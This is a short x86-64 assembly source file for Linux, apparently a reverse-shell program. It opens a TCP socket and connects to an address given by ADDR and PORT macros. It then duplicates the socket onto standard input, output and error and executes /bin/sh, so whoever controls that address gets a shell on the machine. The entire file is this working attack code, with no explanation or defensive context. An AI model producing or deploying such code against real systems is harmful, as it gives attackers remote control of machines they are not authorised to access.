; .intel_syntax noprefix
global _start

#include "../syscall.s"
#include "../inet.s"

; rdi, rsi, rdx
section .text
_start:
  SC_socket AF_INET, SOCK_STREAM, 0
  test rax, rax         ; if socket(...) < -1
  js quit               ; { return 1; }
  mov [abs s], rax      ; s = socket(...)

  lea rsi, addr
  SC_connect rax, rsi, addr_size
  test rax, rax
  js close_quit

  SC_dup2 [abs s], 0
  SC_dup2 [abs s], 1
  SC_dup2 [abs s], 2

  SC_execve sh, 0, 0

close_quit:
  SC_close [abs s]

quit:
  SC_exit 0

section .bss
  s resd 1

section .data
  sh db "/bin/sh", 0
  addr:
  istruc addr_in
    at addr_in.fam, dw 2
    at addr_in.port,  dw PORT
    at addr_in.addr, dd ADDR
    at addr_in.p, dd 0
  iend
  addr_size equ $ - addr

; Vim: set expandtab tabstop=2 shiftwidth=2:
